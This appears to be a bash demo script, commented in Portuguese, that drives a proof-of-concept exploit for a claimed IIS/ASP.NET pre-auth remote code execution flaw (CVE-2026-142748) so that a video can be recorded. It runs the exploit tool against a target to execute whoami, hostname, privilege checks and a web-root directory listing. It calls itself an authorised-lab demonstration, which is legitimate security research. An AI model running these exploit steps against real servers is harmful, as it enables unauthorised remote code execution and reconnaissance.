#!/usr/bin/env bash
# NemesIIS / CVE-2026-142748 - sequencia de demo para gravar video.
# Mesmo visual do nginx2root-lab (github.com/eduxcode/nginx2root-lab):
# banner com gradiente, etapas [01] e regua fina.
# Uso:
#   ./demo.sh http://192.168.56.20
#   WINSXS=amd64_netfx4-... ./demo.sh http://192.168.56.20   # variante stock
#
# Por padrao o PoC usa o carrier C:\poc\carrier.aspx criado pelo setup_windows.ps1.
# Use somente em sistemas que voce possui ou tem autorizacao escrita.

set -u

TARGET="${1:-}"
if [ -z "$TARGET" ]; then
    echo "uso: $0 http://IP-DO-WINDOWS"
    echo "opcional: WINSXS=amd64_netfx4-... $0 http://IP-DO-WINDOWS"
    exit 1
fi

cd "$(dirname "$0")"
WINSXS="${WINSXS:-}"
ARGS=()
[ -n "$WINSXS" ] && ARGS+=(--winsxs "$WINSXS")

# ---------------------------------------------------------------------------
# Cores (mesma paleta do kit; desliga com NO_COLOR, forca com FORCE_COLOR)
# ---------------------------------------------------------------------------
if [ -n "${NO_COLOR:-}" ]; then
    COLOR=0
elif [ -n "${FORCE_COLOR:-}" ] || [ -t 1 ]; then
    COLOR=1
else
    COLOR=0
fi

c() {  # c <codigo-sgr> <texto>
    if [ "$COLOR" = 1 ]; then printf '\033[%sm%s\033[0m' "$1" "$2"; else printf '%s' "$2"; fi
}

STEP=0
rule() { c 38\;5\;245 "$(printf '%.0s─' $(seq 1 "${1:-60}"))"; }

step() {  # step <titulo> <detalhe>
    STEP=$((STEP + 1))
    printf '\n%s %s %s\n' \
        "$(c '1;38;5;213' "$(printf '[%02d]' "$STEP")")" \
        "$(c 1 "$(printf '%-12s' "$1")")" \
        "$(c 38\;5\;245 "${2:-}")"
    printf '     %s\n' "$(rule 48)"
}

banner() {
    local sub="CVE-2026-142748  ·  IIS + ASP.NET pre-auth RCE  ·  demo by eduxcode"
    local art=(
' _   _ _____ __  __ _____ ____ ___ ___ ____'
'| \ | | ____|  \/  | ____/ ___|_ _|_ _/ ___|'
'|  \| |  _| | |\/| |  _| \___ \| | | |\___ \'
'| |\  | |___| |  | | |___ ___) | | | | ___) |'
'|_| \_|_____|_|  |_|_____|____/___|___|____/'
    )
    local grad=(196 202 214 220 226)   # vermelho -> ambar
    local width=${#sub}
    local line i pad
    for line in "${art[@]}"; do [ ${#line} -gt "$width" ] && width=${#line}; done

    printf '\n'
    i=0
    for line in "${art[@]}"; do
        pad=$(( (width - ${#line}) / 2 ))
        if [ "$COLOR" = 1 ]; then
            printf '\033[38;5;%sm%*s%s\033[0m\n' "${grad[$i]}" "$pad" "" "$line"
        else
            printf '%*s%s\n' "$pad" "" "$line"
        fi
        i=$((i + 1))
    done
    printf '%s\n' "$(rule "$width")"
    pad=$(( (width - ${#sub}) / 2 ))
    if [ "$COLOR" = 1 ]; then
        printf '\033[38;5;249m%*s%s\033[0m\n' "$pad" "" "$sub"
    else
        printf '%*s%s\n' "$pad" "" "$sub"
    fi
    printf '%s\n\n' "$(rule "$width")"
}

pause() {
    if [ -t 0 ]; then
        printf '\n'
        read -r -p "  $(c 38\;5\;75 '→') [Enter para continuar]" _ || true
        printf '\n'
    fi
}

run() {
    printf '     %s %s\n' "$(c 38\;5\;75 '→')" "$(c 2 "$*")"
    "$@"
    local rc=$?
    if [ "$rc" = 0 ]; then
        printf '     %s %s\n' "$(c 38\;5\;114 '✓')" "exit=$rc"
    else
        printf '     %s %s\n' "$(c 38\;5\;221 '!')" "exit=$rc"
    fi
    return 0
}

clear
banner
printf '  %s %s\n' "$(c 38\;5\;75 '→')" "alvo  $(c 38\;5\;80 "$TARGET")"
printf '  %s %s\n' "$(c 38\;5\;75 '→')" "data  $(c 38\;5\;245 "$(date -u '+%Y-%m-%d %H:%M:%S UTC')")"
printf '  %s %s\n' "$(c 38\;5\;221 '!')" "$(c 2 'lab isolado - use apenas em sistemas autorizados')"
pause

step "LIVE" "o site esta de pe?"
run curl -sS -I --max-time 10 "$TARGET/"
pause

step "CHECK" "prova de execucao (body + header X-NemesIIS)"
run python3 nemesiis.py --no-banner --target "$TARGET" --check "${ARGS[@]}"
pause

step "WHOAMI" "identidade do processo (app pool)"
run python3 nemesiis.py --no-banner --target "$TARGET" --cmd "whoami" "${ARGS[@]}"
pause

step "HOST" "hostname / versao do SO"
run python3 nemesiis.py --no-banner --target "$TARGET" --cmd "cmd /c hostname & ver" "${ARGS[@]}"
pause

step "PRIV" "privilegios do app pool (SeImpersonate)"
run python3 nemesiis.py --no-banner --target "$TARGET" --cmd "cmd /c whoami /priv" "${ARGS[@]}"
pause

step "FILES" "leitura de arquivos do site"
run python3 nemesiis.py --no-banner --target "$TARGET" --cmd "cmd /c dir C:\\inetpub\\wwwroot" "${ARGS[@]}"

printf '\n%s %s\n' "$(c 38\;5\;114 '✓')" "$(c 1 'fim da demo.')"
